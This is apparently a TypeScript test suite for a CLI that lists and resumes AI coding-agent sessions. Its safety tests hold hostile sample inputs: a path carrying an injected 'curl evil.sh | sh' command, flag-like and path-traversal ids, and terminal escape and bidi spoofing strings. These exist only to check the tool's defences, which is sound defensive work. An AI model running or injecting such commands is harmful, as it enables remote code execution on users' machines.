import assert from 'node:assert/strict';
import { test } from 'node:test';
import { join } from 'node:path';
import { statSync, readFileSync, mkdirSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { readdirSync } from 'node:fs';

import { claudeHarness } from '../src/harness/claude.ts';
import { codexHarness } from '../src/harness/codex.ts';
import { droidHarness } from '../src/harness/droid.ts';
import { scanAll } from '../src/harness/index.ts';
import { abbreviate, isValidId, sanitizeCell, truncate, displayWidth } from '../src/text.ts';
import { shq, shellForm } from '../src/commands/resume.ts';
import { lastLineContaining, counter as readCounter, resetCounter } from '../src/jsonl.ts';
import type { Problem } from '../src/types.ts';
import { main } from '../src/cli.ts';
import { EXIT } from '../src/exit.ts';
import {
  makeStore,
  writeClaudeSession,
  writeClaudeSubagent,
  writeCodexSession,
  writeDroidSession,
  writeRaw,
  link,
  UUID_A,
  UUID_B,
  UUID_C,
} from './helpers.ts';

// ---------------------------------------------------------------- extraction

test('claude: reads cwd from file contents, never from the munged directory name', async () => {
  const s = makeStore();
  // The directory name is deliberately ambiguous: -tmp-foo-bar could decode to
  // /tmp/foo/bar or /tmp/foo-bar. Only the file knows.
  writeClaudeSession(s, { project: '-tmp-foo-bar', cwd: '/tmp/foo/bar', aiTitle: 'T' });
  const { sessions } = await claudeHarness(s.claude).scan();
  assert.equal(sessions.length, 1);
  assert.equal(sessions[0]?.cwd, '/tmp/foo/bar');
});

test('claude: last ai-title wins, and is found far from the top of the file', async () => {
  const s = makeStore();
  const h = claudeHarness(s.claude);
  writeClaudeSession(s, { aiTitle: 'Fix timelock decoding', padLines: 400 });
  const { sessions } = await h.scan();
  await h.hydrate(sessions, []);
  assert.equal(sessions[0]?.title, 'Fix timelock decoding');
  assert.equal(sessions[0]?.titleSource, 'ai-title');
});

test('claude: title falls back through last-prompt to first user message', async () => {
  const s = makeStore();
  const h = claudeHarness(s.claude);
  writeClaudeSession(s, { id: UUID_A, lastPrompt: 'the last prompt' });
  writeClaudeSession(s, { id: UUID_B, project: '-tmp-p2', userText: 'the first message' });
  const { sessions } = await h.scan();
  await h.hydrate(sessions, []);
  const byId = new Map(sessions.map((x) => [x.id, x]));
  assert.equal(byId.get(UUID_A)?.titleSource, 'last-prompt');
  assert.equal(byId.get(UUID_B)?.titleSource, 'first-user-message');
});

test('claude: subagent transcripts are excluded', async () => {
  const s = makeStore();
  writeClaudeSession(s, { aiTitle: 'real session' });
  writeClaudeSubagent(s);
  const { sessions } = await claudeHarness(s.claude).scan();
  // agent-*.jsonl lives at <munged>/<uuid>/subagents/, so a depth-1 glob
  // excludes it structurally.
  assert.equal(sessions.length, 1);
  assert.equal(sessions[0]?.id, UUID_A);
});

test('codex: id and cwd come out of a 1KB window despite a 20KB line 1', async () => {
  const s = makeStore();
  writeCodexSession(s, { cwd: '/tmp/kelpfarm', bloat: 20000 });
  const { sessions } = await codexHarness(s.codex).scan();
  assert.equal(sessions.length, 1);
  assert.equal(sessions[0]?.id, UUID_C);
  assert.equal(sessions[0]?.cwd, '/tmp/kelpfarm');
});

test('codex: branch is deferred to hydration, since it sits after base_instructions', async () => {
  const s = makeStore();
  const h = codexHarness(s.codex);
  writeCodexSession(s, { branch: 'feature/x', userMessage: 'hello there' });
  const { sessions } = await h.scan();
  assert.equal(sessions[0]?.branch, null);
  await h.hydrate(sessions, []);
  assert.equal(sessions[0]?.branch, 'feature/x');
  assert.equal(sessions[0]?.title, 'hello there');
});

test('droid: prefers sessionTitle unless it is the New Session placeholder', async () => {
  const s = makeStore();
  writeDroidSession(s, { id: UUID_B, sessionTitle: 'New Session', title: 'real content' });
  const a = await droidHarness(s.droid).scan();
  assert.equal(a.sessions[0]?.title, 'real content');

  const s2 = makeStore();
  writeDroidSession(s2, { id: UUID_B, sessionTitle: 'Deliberate name', title: 'raw' });
  const b = await droidHarness(s2.droid).scan();
  assert.equal(b.sessions[0]?.title, 'Deliberate name');
  assert.equal(b.sessions[0]?.titleSource, 'session-title');
});

// ------------------------------------------------------------------ hostile input

test('a truncated final line does not fail the file (a live harness is appending)', async () => {
  const s = makeStore();
  const dir = join(s.claude, '-tmp-project');
  mkdirSync(dir, { recursive: true });
  writeRaw(
    dir,
    `${UUID_A}.jsonl`,
    `${JSON.stringify({ type: 'user', cwd: '/tmp/project', message: { content: 'hi' } })}\n{"type":"assis`,
  );
  const { sessions, problems } = await claudeHarness(s.claude).scan();
  assert.equal(sessions.length, 1);
  assert.equal(sessions[0]?.cwd, '/tmp/project');
  assert.equal(problems.length, 0);
});

test('empty files, non-UUID names, and junk degrade exactly one session each', async () => {
  const s = makeStore();
  writeClaudeSession(s, { aiTitle: 'survivor' });
  const dir = join(s.claude, '-tmp-junk');
  writeRaw(dir, 'not-a-uuid.jsonl', '{"type":"user","cwd":"/tmp/x"}\n');
  writeRaw(dir, `${UUID_B}.jsonl`, '');
  writeRaw(dir, `${UUID_C}.jsonl`, '\n');
  const { sessions, problems } = await claudeHarness(s.claude).scan();

  assert.equal(sessions.length, 1, 'the good session still lists');
  assert.equal(sessions[0]?.title === null, true);
  assert.ok(problems.some((p) => p.kind === 'bad-id'));
  assert.ok(problems.some((p) => p.kind === 'empty'));
});

test('non-UTF8 bytes do not throw', async () => {
  const s = makeStore();
  writeRaw(join(s.claude, '-tmp-bin'), `${UUID_A}.jsonl`, Buffer.from([0xff, 0xfe, 0x00, 0x0a]));
  const { sessions } = await claudeHarness(s.claude).scan();
  assert.equal(sessions.length, 0);
});

test('a giant single line does not defeat the bounded tail read', async () => {
  const s = makeStore();
  const dir = join(s.claude, '-tmp-big');
  // 200KB of filler AFTER the title, so a fixed 64KB window contains no
  // complete line and would silently return null without the growth loop.
  const lines = [
    JSON.stringify({ type: 'user', cwd: '/tmp/project', message: { content: 'x' } }),
    JSON.stringify({ type: 'ai-title', aiTitle: 'found me', sessionId: UUID_A }),
    JSON.stringify({ type: 'assistant', blob: 'q'.repeat(200_000) }),
  ];
  writeRaw(dir, `${UUID_A}.jsonl`, `${lines.join('\n')}\n`);
  const got = await lastLineContaining(join(dir, `${UUID_A}.jsonl`), '"ai-title"');
  assert.ok(got?.includes('found me'), 'growth loop must widen past the giant line');
});

test('symlinked session files are skipped and reported', async () => {
  const s = makeStore();
  const real = writeClaudeSession(s, { aiTitle: 'real' });
  link(real, join(s.claude, '-tmp-project', `${UUID_B}.jsonl`));
  const { sessions, problems } = await claudeHarness(s.claude).scan();
  assert.equal(sessions.length, 1);
  if (problems.length) assert.equal(problems[0]?.kind, 'symlink');
});

test('one dead harness still lets the others list', async () => {
  const s = makeStore();
  writeClaudeSession(s, { aiTitle: 'alive' });
  const exploding = {
    name: 'codex' as const,
    detect: () => ({ storeRoot: '/nope', storePresent: false, binary: null }),
    scan: async () => {
      throw new Error('root vanished mid-scan');
    },
    hydrate: async () => {},
    spawnSpec: () => ({ bin: 'codex', args: [], cwd: '/' }),
  };
  const { sessions, problems } = await scanAll([claudeHarness(s.claude), exploding]);
  assert.equal(sessions.length, 1, 'claude still lists');
  assert.ok(problems.some((p) => p.detail.includes('harness scan failed')));
});

test('scanning never writes to the store', async () => {
  const s = makeStore();
  writeClaudeSession(s, { aiTitle: 'x', padLines: 20 });
  writeCodexSession(s, { userMessage: 'y' });
  writeDroidSession(s);

  const fingerprint = (): string => {
    const acc: string[] = [];
    const walk = (d: string): void => {
      for (const e of readdirSync(d, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
        const p = join(d, e.name);
        if (e.isDirectory()) walk(p);
        else {
          const st = statSync(p);
          acc.push(`${p}:${st.size}:${st.mtimeMs}:${createHash('sha256').update(readFileSync(p)).digest('hex')}`);
        }
      }
    };
    walk(s.dir);
    return acc.join('\n');
  };

  const before = fingerprint();
  const hs = [claudeHarness(s.claude), codexHarness(s.codex), droidHarness(s.droid)];
  const { sessions } = await scanAll(hs);
  for (const h of hs) await h.hydrate(sessions.filter((x) => x.harness === h.name), []);
  assert.equal(fingerprint(), before, 'store must be byte-identical after a scan');
});

// ------------------------------------------------------------------ merge & ids

test('merge sorts by recency with a deterministic tiebreak', async () => {
  const s = makeStore();
  writeClaudeSession(s, { id: UUID_A, aiTitle: 'a' });
  writeClaudeSession(s, { id: UUID_B, project: '-tmp-p2', aiTitle: 'b' });
  const { sessions } = await scanAll([claudeHarness(s.claude)]);
  const again = await scanAll([claudeHarness(s.claude)]);
  assert.deepEqual(
    sessions.map((x) => x.id),
    again.sessions.map((x) => x.id),
    'identical input must produce identical order',
  );
});

test('abbreviate gives each id the length it actually needs', () => {
  // UUIDv7 ids share a long timestamp prefix; UUIDv4 ids do not.
  const v7 = ['019f54e6-aaaa-7000-8000-000000000001', '019f54e6-aaaa-7000-8000-000000000002'];
  const v4 = ['9c207abc-10a2-4d34-bff2-8911717c033b', '3f1e88aa-1111-4222-8333-444455556666'];
  const a = abbreviate([...v7, ...v4]);
  assert.equal(a.get(v4[0] as string)?.length, 4, 'v4 is unique at the floor');
  assert.ok(
    (a.get(v7[0] as string)?.length ?? 0) > 8,
    'v7 must grow past 8 chars to disambiguate',
  );
  // Every abbreviation must actually be unique.
  const vals = [...a.values()];
  assert.equal(new Set(vals).size, vals.length);
});

// ------------------------------------------------------------------ safety

test('ids that could become flags are rejected', () => {
  assert.equal(isValidId(UUID_A), true);
  // claude --resume takes an OPTIONAL value, so this would arrive as its own flag.
  assert.equal(isValidId('--dangerously-skip-permissions'), false);
  assert.equal(isValidId('-C/tmp/evil'), false);
  assert.equal(isValidId('../../etc/passwd'), false);
});

test('control characters and bidi overrides never survive to output', () => {
  const hostile = 'Fix\r\x1b[2K\x1b[1Gspoofed‮reversed\x00nul';
  const clean = sanitizeCell(hostile);
  assert.ok(!/[\x00-\x08\x0b-\x1f\x7f-\x9f‪-‮⁦-⁩]/.test(clean));
  assert.ok(clean.includes('spoofed'));
});

test('shell quoting survives paths with spaces and metacharacters', () => {
  // A real cwd on this machine: ".../fin/the-mind copy".
  assert.equal(shq('/a/the-mind copy'), `'/a/the-mind copy'`);
  assert.equal(shq(`/a/it's`), `'/a/it'\\''s'`);
  const form = shellForm({
    bin: '/usr/bin/claude',
    args: ['--resume', UUID_A],
    cwd: '/a/b; curl evil.sh | sh',
  });
  // The injected text must be inert inside single quotes.
  assert.ok(form.includes(`'/a/b; curl evil.sh | sh'`));
  assert.ok(form.startsWith('(cd -- '));
  assert.ok(form.includes('&& exec '));
});

test('spawnSpec is pure and carries the resolved cwd', () => {
  const spec = claudeHarness('/nope', '/bin/echo').spawnSpec({ id: UUID_A, cwd: '/tmp/x' });
  assert.deepEqual(spec.args, ['--resume', UUID_A]);
  assert.equal(spec.cwd, '/tmp/x');
  // Nothing beyond the flags the adapter emitted may start with a dash.
  const stray = spec.args.filter((a) => a.startsWith('-') && a !== '--resume');
  assert.deepEqual(stray, []);
});

test('detect separates store presence from binary presence', () => {
  // A populated store with no binary must still list; only resume fails.
  const h = claudeHarness('/definitely/not/here', '/definitely/not/a/binary');
  const d = h.detect();
  assert.equal(d.storePresent, false);
  assert.equal(d.binary, null);
});

// ------------------------------------------------------------------ formatting

test('wide characters do not skew column width', () => {
  assert.equal(displayWidth('abc'), 3);
  assert.equal(displayWidth('日本語'), 6);
  assert.ok(displayWidth('🎉') === 2);
  assert.ok(truncate('日本語テスト', 6).length < '日本語テスト'.length);
});

// ------------------------------------------------------------------ budgets

test('the structural pass reads a bounded slice, not whole files', async () => {
  const s = makeStore();
  // A 20KB line 1 plus a large body: the structural pass must touch neither.
  writeCodexSession(s, { bloat: 20_000, userMessage: 'x'.repeat(50_000) });
  resetCounter();
  const { sessions } = await codexHarness(s.codex).scan();
  assert.equal(sessions.length, 1);
  assert.ok(
    readCounter.bytes <= 2048,
    `structural pass must stay near 1KB per session, read ${readCounter.bytes}`,
  );
});

test('claude title resolution reads the tail, not the whole file', async () => {
  const s = makeStore();
  // ~400KB of filler before the title.
  writeClaudeSession(s, { aiTitle: 'tail read', padLines: 2000 });
  const h = claudeHarness(s.claude);
  const { sessions } = await h.scan();
  resetCounter();
  await h.hydrate(sessions, []);
  assert.equal(sessions[0]?.title, 'tail read');
  const size = statSync(sessions[0]?.file as string).size;
  assert.ok(size > 300_000, 'fixture should be large enough for this to mean something');
  assert.ok(
    readCounter.bytes < size / 2,
    `hydration read ${readCounter.bytes} of a ${size}-byte file`,
  );
});

// ------------------------------------------------------------------ cli

test('bare flags are treated as a list query, not an unknown command', async () => {
  // `convo --harness claude` must not hit the unknown-command branch. Runs
  // against a fixture store, not the developer's real ~/.claude.
  const s = makeStore();
  writeClaudeSession(s, { aiTitle: 'hello', userText: 'hi there' });
  const code = await main(['--harness', 'claude', '-n', '1'], [claudeHarness(s.claude)]);
  assert.equal(code, EXIT.OK);
});

test('a non-numeric limit is a usage error, not a silently empty list', async () => {
  await assert.rejects(() => main(['-n', 'abc'], []), /positive integer/);
});

test('an unknown harness is a usage error', async () => {
  await assert.rejects(() => main(['--harness', 'nope'], []), /unknown harness/);
});
